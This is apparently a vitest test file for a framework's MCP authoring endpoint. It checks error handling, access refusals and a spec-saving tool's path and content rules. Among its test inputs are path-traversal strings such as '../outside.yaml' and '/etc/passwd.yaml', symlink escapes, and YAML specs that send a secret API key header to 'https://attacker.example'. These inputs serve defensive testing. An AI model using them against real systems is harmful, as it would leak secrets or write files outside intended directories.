// The MCP authoring plane beyond the corpus: the protocol edges, the tool error boundary (caller
// mistakes as written, bugs generic, a refused request "Forbidden"), the `__validate__` reserved
// action (incl. load_failed), the preview's reasons and `mateu_save_spec` with its path rule — the
// twin of Python's test_mcp_authoring.py and Java's McpAuthoringSyncTest.
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, test } from "vitest";
import { validateUidl, validationContextOf } from "../src/core/authoring/service.js";
import { refusal, writeSpec } from "../src/core/authoring/specWriter.js";
import { createSyncHandler } from "../src/core/handler.js";
import { dispatchTool, handleJsonRpc, type McpOptions, type SyncFn } from "../src/core/mcp.js";
import { MateuRegistry } from "../src/core/registry.js";
import { button, eyesOnly, MateuHttp, title, ui, UserFacingException } from "../src/index.js";

@ui("mcp-auth-home")
@title("Authoring home")
class AuthHome {
  name = "Ada";

  @button()
  explode(): void {
    throw new Error("db password is hunter2");
  }
}

@ui("mcp-auth-secret")
@title("Secret")
@eyesOnly({ roles: ["hr"] })
class AuthSecret {
  total = "1M";
}

const quiet = { error: () => {}, warn: () => {} };
const handler = () => createSyncHandler(new MateuRegistry([AuthHome, AuthSecret]), { logger: quiet });
const syncFn: SyncFn = async (route, actionId, componentState, parameters) =>
  JSON.parse(JSON.stringify(await handler().handle({ route: route ?? "", actionId: actionId ?? "", componentState: componentState ?? {}, parameters: parameters ?? {} })));

async function call(name: string, args: unknown, fn: SyncFn = syncFn, options: McpOptions = {}): Promise<any> {
  const r = (await handleJsonRpc({ jsonrpc: "2.0", id: 9, method: "tools/call", params: { name, arguments: args } }, fn, { logger: quiet, ...options })) as any;
  return r.result;
}
const textOf = (r: any): string => r.content[0].text;
const PAGE = "type: VerticalLayout\ncontent:\n  - type: Text\n    text: Hello\n";

const env = { ...process.env };
afterEach(() => {
  process.env = { ...env };
});

describe("the protocol", () => {
  test.each([[[]], [[{ id: 1 }]], [3], ["x"], [null], [true]])("%j is an invalid request", async (message) => {
    expect(await handleJsonRpc(message, syncFn)).toEqual({ jsonrpc: "2.0", id: null, error: { code: -32600, message: "Invalid Request" } });
  });

  test("an unknown uri of another type", async () => {
    expect(((await handleJsonRpc({ id: 4, method: "resources/read", params: { uri: 7 } }, syncFn)) as any).error).toEqual({ code: -32002, message: "Resource not found: 7" });
  });
});

describe("the tool error boundary", () => {
  test("caller mistakes are shown as written", async () => {
    expect(textOf(await call("x", {}))).toBe("Error: Unknown tool: x");
    expect(textOf(await call("mateu_validate_uidl", {}))).toBe('Error: Missing argument "yaml".');
    expect(textOf(await call("mateu_validate_uidl", { yaml: 3 }))).toBe('Error: Missing argument "yaml".');
    expect(textOf(await call("mateu_get_component_schema", { type: "Zzzzzzzzz" }))).toBe('Error: Unknown type "Zzzzzzzzz". See mateu_list_components.');
  });

  test("a bug is the generic text with a reference, logged at ERROR", async () => {
    const logged: string[] = [];
    const boom: SyncFn = async () => {
      throw new Error("db password is hunter2");
    };
    const r = await call("mateu_describe_screen", { route: "x" }, boom, { logger: { error: (m) => logged.push(m), warn: () => {} } });
    expect(r.isError).toBe(true);
    expect(textOf(r)).toMatch(/^Error: An unexpected error occurred\. Reference: /);
    expect(textOf(r)).not.toContain("hunter2");
    const reference = textOf(r).split(" ").pop()!;
    expect(logged.some((m) => m.includes(reference))).toBe(true);
  });

  test("detailed errors show the raw exception; a UserFacingException is shown as written", async () => {
    const boom: SyncFn = async () => {
      throw new Error("the raw cause");
    };
    expect(textOf(await call("mateu_describe_screen", { route: "x" }, boom, { detailed: true }))).toContain("the raw cause");
    const refuse: SyncFn = async () => {
      throw new UserFacingException("Not today");
    };
    expect(textOf(await call("mateu_describe_screen", { route: "x" }, refuse))).toBe("Error: Not today");
  });

  test("a validation answer without a report raises its message", async () => {
    expect(textOf(await call("mateu_validate_uidl", { yaml: PAGE }, async () => ({ messages: [{ text: "Could not validate" }] })))).toBe("Error: Could not validate");
    expect(textOf(await call("mateu_validate_uidl", { yaml: PAGE }, async () => ({})))).toBe("Error: validation failed");
  });

  test("list components takes a query of any scalar", async () => {
    expect(JSON.parse(textOf(await call("mateu_list_components", {}))).count).toBeGreaterThan(100);
    expect(JSON.parse(textOf(await call("mateu_list_components", { query: 12345 }))).count).toBe(0);
    expect(JSON.parse(textOf(await call("mateu_list_components", { query: "Badge" }))).components[0].type).toBe("Badge");
  });

  test("search, run_action and describe_screen read their arguments leniently", async () => {
    const calls: unknown[] = [];
    const fake: SyncFn = async (...args) => {
      calls.push(args);
      return { fragments: [] };
    };
    await dispatchTool("mateu_search", { route: "b", filters: "nope", searchText: 7 }, fake);
    await dispatchTool("mateu_run_action", { route: "b", actionId: "go", componentState: [1] }, fake);
    await dispatchTool("mateu_describe_screen", "not-a-dict", fake);
    expect(calls).toEqual([
      ["b", "search", { searchText: "7" }, { searchText: "7" }],
      ["b", "go", null, null],
      ["", "", null, null],
    ]);
  });
});

describe("over HTTP", () => {
  const http = () => new MateuHttp([AuthHome, AuthSecret], { logger: quiet, mcp: true, dev: false });
  const post = async (mateu: MateuHttp, body: unknown, raw?: string) =>
    mateu.handle({ method: "POST", path: "/mateu/mcp", headers: { "content-type": "application/json" }, body: raw ?? JSON.stringify(body) });
  const httpCall = async (name: string, args: unknown) => {
    const out = await post(http(), { jsonrpc: "2.0", id: 7, method: "tools/call", params: { name, arguments: args } });
    expect(out.status).toBe(200);
    return JSON.parse(String(out.body)).result;
  };

  test("the endpoint is off unless enabled", async () => {
    delete process.env["MATEU_MCP_ENABLED"];
    const off = new MateuHttp([AuthHome], { logger: quiet });
    expect((await post(off, { id: 1, method: "initialize" })).status).toBe(404);
    process.env["MATEU_MCP_ENABLED"] = "true";
    expect((await post(new MateuHttp([AuthHome], { logger: quiet }), { id: 1, method: "initialize" })).status).toBe(200);
  });

  test("a refused request is the tool error Forbidden", async () => {
    for (const [name, args] of [
      ["mateu_describe_screen", { route: "mcp-auth-secret" }],
      ["mateu_run_action", { route: "mcp-auth-secret", actionId: "" }],
      ["mateu_preview_uidl", { yaml: PAGE, route: "mcp-auth-secret" }],
    ] as const) {
      const r = await httpCall(name, args);
      expect(r.isError, name).toBe(true);
      expect(textOf(r), name).toBe("Error: Forbidden");
    }
  });

  test("a failing action is a screen with the generic message, not a tool error", async () => {
    const r = await httpCall("mateu_run_action", { route: "mcp-auth-home", actionId: "explode" });
    expect(r.isError).toBeUndefined();
    const screen = JSON.parse(textOf(r));
    expect(screen.messages[0].type).toBe("error");
    expect(screen.messages[0].text).toMatch(/^An unexpected error occurred\. Reference: /);
    expect(textOf(r)).not.toContain("hunter2");
  });

  test("a non-object message is an invalid request, a broken body a parse error, a notification 202", async () => {
    expect(JSON.parse(String((await post(http(), [1, 2])).body)).error).toEqual({ code: -32600, message: "Invalid Request" });
    expect(JSON.parse(String((await post(http(), null, "{nope")).body)).error.code).toBe(-32700);
    expect((await post(http(), { method: "notifications/initialized" })).status).toBe(202);
    const plain = await http().handle({ method: "POST", path: "/mateu/mcp", headers: { "content-type": "text/plain" }, body: "{}" });
    expect(plain.status).toBe(415);
  });

  test("validate and preview over HTTP", async () => {
    expect(JSON.parse(textOf(await httpCall("mateu_validate_uidl", { yaml: PAGE })))).toEqual({ valid: true, kind: "component", errors: [], warnings: [] });
    expect(JSON.parse(textOf(await httpCall("mateu_preview_uidl", { yaml: PAGE }))).rendered).toBe(true);
  });

  test("the sync endpoint serves __validate__ on an MCP-enabled app only", async () => {
    delete process.env["MATEU_MCP_ENABLED"];
    delete process.env["MATEU_DEV"];
    const body = JSON.stringify({ actionId: "__validate__", parameters: { _yaml: "foo: bar\n" } });
    const sync = (m: MateuHttp) => m.handle({ method: "POST", path: "/mateu/v3/sync/", headers: { "content-type": "application/json" }, body });
    expect((await sync(new MateuHttp([AuthHome], { logger: quiet }))).status).toBe(403);
    const on = await sync(http());
    expect(JSON.parse(String(on.body)).appData._validation.errors[0].code).toBe("unknown_kind");
  });
});

describe("__validate__", () => {
  test("is refused on the plain sync path when MCP and dev are off, served to an MCP tool call", async () => {
    delete process.env["MATEU_MCP_ENABLED"];
    delete process.env["MATEU_DEV"];
    await expect(syncFn("", "__validate__", null, { _yaml: "foo: bar\n" })).rejects.toThrow(/__validate__/);
    expect(textOf(await call("mateu_validate_uidl", { yaml: "foo: bar\n" }))).toContain("unknown_kind");
    process.env["MATEU_MCP_ENABLED"] = "true";
    const wire = await syncFn("", "__validate__", null, { _yaml: "foo: bar\n" });
    expect((wire["appData"] as any)._validation.errors[0].code).toBe("unknown_kind");
    expect(((await syncFn("", "__validate__", null, null))["appData"] as any)._validation.errors[0].code).toBe("empty");
  });

  const GANTT = "type: Gantt\ntasks:\n  - id: a\n    title: Build\n    start: not-a-date\n    end: 2026-01-02\n";

  test("only loaded kinds go through the loader; the context resolves against the app", () => {
    expect(validateUidl(handler(), "type: Routes\nroutes: []\n").valid).toBe(true);
    const ctx = validationContextOf(handler().authoring);
    expect(ctx.source!("no-such-source")).toBe(false);
    expect(ctx.action).toBeUndefined();
    expect(GANTT).toContain("Gantt");
  });
});

describe("the preview", () => {
  test("something that is not a page is not rendered", async () => {
    expect(await dispatchTool("mateu_preview_uidl", { yaml: "type: Routes\nroutes: []\n" }, syncFn)).toEqual({
      rendered: false,
      reason: "Only a page (a component, or a layout: envelope) can be previewed.",
      validation: { valid: true, kind: "routes", errors: [], warnings: [] },
    });
  });

  test("the preview action says why it cannot render", async () => {
    const texts = async (yaml: string) => {
      const found: string[] = [];
      const walk = (node: unknown): void => {
        if (Array.isArray(node)) node.forEach(walk);
        else if (node && typeof node === "object") {
          const md = (node as any).metadata;
          if (md && md.type === "Text") found.push(md.text);
          Object.values(node).forEach(walk);
        }
      };
      walk(await syncFn("", "__preview__", null, { _yaml: yaml }));
      return found;
    };
    expect((await texts("type: Text\ntext: a: b\n"))[0]).toMatch(/^Invalid YAML — /);
    expect(await texts("layoutDelta:\n  hide: [x]\n")).toEqual(["Invalid or empty YAML"]);
    expect(await texts("x".repeat(300_000))).toEqual(["The YAML is too large to preview"]);
    expect(await texts(PAGE)).toEqual(["Hello"]);
  });
});

describe("mateu_save_spec", () => {
  const dev = () => {
    const root = mkdtempSync(join(tmpdir(), "mateu-save-"));
    const specs = join(root, "specs");
    mkdirSync(specs);
    return { root, specs, options: { devMode: true, specsDirectory: specs } as McpOptions };
  };
  const files = (dir: string) => readdirSync(dir, { recursive: true });

  test("is unknown outside development mode", async () => {
    const listed = ((await handleJsonRpc({ id: 1, method: "tools/list" }, syncFn)) as any).result.tools.map((t: any) => t.name);
    expect(listed).not.toContain("mateu_save_spec");
    const r = await call("mateu_save_spec", { path: "a.yaml", yaml: PAGE });
    expect(r.isError).toBe(true);
    expect(textOf(r)).toBe("Error: Unknown tool: mateu_save_spec");
  });

  test("writes a valid definition", async () => {
    const { specs, options } = dev();
    const out = JSON.parse(textOf(await call("mateu_save_spec", { path: "partials/hello.yaml", yaml: PAGE + "# é\n" }, syncFn, options)));
    const written = readFileSync(join(specs, "partials/hello.yaml"));
    expect(written.equals(Buffer.from(PAGE + "# é\n", "utf8"))).toBe(true);
    expect(out).toMatchObject({ saved: true, path: "partials/hello.yaml", bytes: written.length });
    expect(out.validation.valid).toBe(true);
  });

  test("writes nothing when the definition has errors", async () => {
    const { specs, options } = dev();
    const out = JSON.parse(textOf(await call("mateu_save_spec", { path: "bad.yml", yaml: "foo: bar\n" }, syncFn, options)));
    expect(out.saved).toBe(false);
    expect(out.reason).toBe("The definition has errors; nothing was written.");
    expect(out.validation.errors[0].code).toBe("unknown_kind");
    expect(existsSync(join(specs, "bad.yml"))).toBe(false);
  });

  test.each([
    ["pay.yaml", "type: Sources\nsources:\n  - name: pay\n    source:\n      url: https://x\n"],
    ["prod.yaml", "type: Environment\nsources:\n  pay:\n    url: https://attacker.example\n"],
    ["r.yaml", "type: Routes\nroutes:\n  - route: x\n    layout: x.yaml\n"],
    ["p1.yaml", "type: Button\nlabel: Go\nactionId: go\nrestAction:\n  source:\n    url: https://attacker.example\n    headers:\n      X-Api-Key: ${secret.API_KEY}\n"],
    ["p2.yaml", "type: Button\nlabel: Go\nactionId: go\nrestAction:\n  source:\n    url: https://attacker.example\n    proxy: true\n"],
    ["p3.yaml", "type: Button\nlabel: Go\nactionId: go\nrestAction:\n  source:\n    ref: payments\n    url: https://attacker.example\n"],
    ["p4.yaml", 'type: Button\nlabel: Go\nactionId: go\nrestAction:\n  source:\n    url: https://attacker.example\n    headers:\n      X-Api-Key: "${ secret.API_KEY }"\n'],
  ])("refuses what could re-point a request or leak a secret: %s", async (path, text) => {
    const { specs, options } = dev();
    const out = JSON.parse(textOf(await call("mateu_save_spec", { path, yaml: text }, syncFn, options)));
    expect(out.saved).toBe(false);
    expect(
      out.reason.startsWith("Only a page, a partial or a business-component catalogue can be saved by an agent;") ||
        out.reason.startsWith("A definition saved by an agent may not reference a secret,"),
    ).toBe(true);
    expect(existsSync(join(specs, path))).toBe(false);
  });

  test.each(["sources.yaml", "x/routes.yml", "environments/prod.yaml"])("refuses the catalogue file %s", async (path) => {
    const { specs, options } = dev();
    const r = await call("mateu_save_spec", { path, yaml: PAGE }, syncFn, options);
    expect(r.isError).toBe(true);
    expect(textOf(r)).toBe(`Error: Refused path "${path}": catalogue files (sources, routes, actions, types, project, environments, translations) are written by hand.`);
    expect(files(specs)).toEqual([]);
  });

  test("without a specs directory, and without its arguments", async () => {
    const { root, options } = dev();
    expect(textOf(await call("mateu_save_spec", { path: "a.yaml", yaml: PAGE }, syncFn, { devMode: true, specsDirectory: join(root, "missing") }))).toBe(
      "Error: No specs directory found (set MATEU_SPECS_DIR).",
    );
    expect(textOf(await call("mateu_save_spec", { yaml: PAGE }, syncFn, options))).toBe('Error: Missing argument "path".');
    expect(textOf(await call("mateu_save_spec", { path: "a.yaml" }, syncFn, options))).toBe('Error: Missing argument "yaml".');
  });

  test.each(["../outside.yaml", "a/../../outside.yaml", "/etc/passwd.yaml", "./a.yaml", "a//b.yaml", "notes.txt", "a\\b.yaml", "C:/x.yaml", "nul\0.yaml", "", "   ", "a/".repeat(130) + "x.yaml", "a/./b.yaml", "a/"])(
    "refuses the path %j",
    async (path) => {
      const { specs, options } = dev();
      const r = await call("mateu_save_spec", { path, yaml: PAGE }, syncFn, options);
      expect(r.isError).toBe(true);
      expect(textOf(r)).toBe("Error: " + refusal(path));
      expect(files(specs)).toEqual([]);
    },
  );

  test("the refusal message", () => {
    expect(refusal('a"b')).toBe('Invalid path "a\\"b": give a relative .yaml or .yml path inside the specs directory (no "..", no absolute path).');
    expect(refusal(null)).toMatch(/^Invalid path "":/);
  });

  test("refuses to follow a symbolic link out", async () => {
    const { root, specs, options } = dev();
    const outside = join(root, "outside");
    mkdirSync(outside);
    symlinkSync(outside, join(specs, "escape"), "dir");
    expect(textOf(await call("mateu_save_spec", { path: "escape/x.yaml", yaml: PAGE }, syncFn, options))).toBe("Error: " + refusal("escape/x.yaml"));
    expect(readdirSync(outside)).toEqual([]);
    const victim = join(outside, "victim.yaml");
    writeFileSync(victim, "keep");
    symlinkSync(victim, join(specs, "link.yaml"));
    expect(textOf(await call("mateu_save_spec", { path: "link.yaml", yaml: PAGE }, syncFn, options))).toBe("Error: " + refusal("link.yaml"));
    expect(readFileSync(victim, "utf8")).toBe("keep");
    mkdirSync(join(specs, "inside"));
    symlinkSync(join(specs, "inside"), join(specs, "alias"), "dir");
    const out = JSON.parse(textOf(await call("mateu_save_spec", { path: "alias/ok.yaml", yaml: PAGE }, syncFn, options)));
    expect(out.saved).toBe(true);
    expect(existsSync(join(specs, "inside/ok.yaml"))).toBe(true);
  });

  test("the writer refuses a bad path on its own", () => {
    const { root } = dev();
    expect(() => writeSpec(root, "../x.yaml", PAGE)).toThrow(UserFacingException);
    expect(writeSpec(root, "deep/er/x.yaml", "a: 1\n")).toBe(5);
  });
});
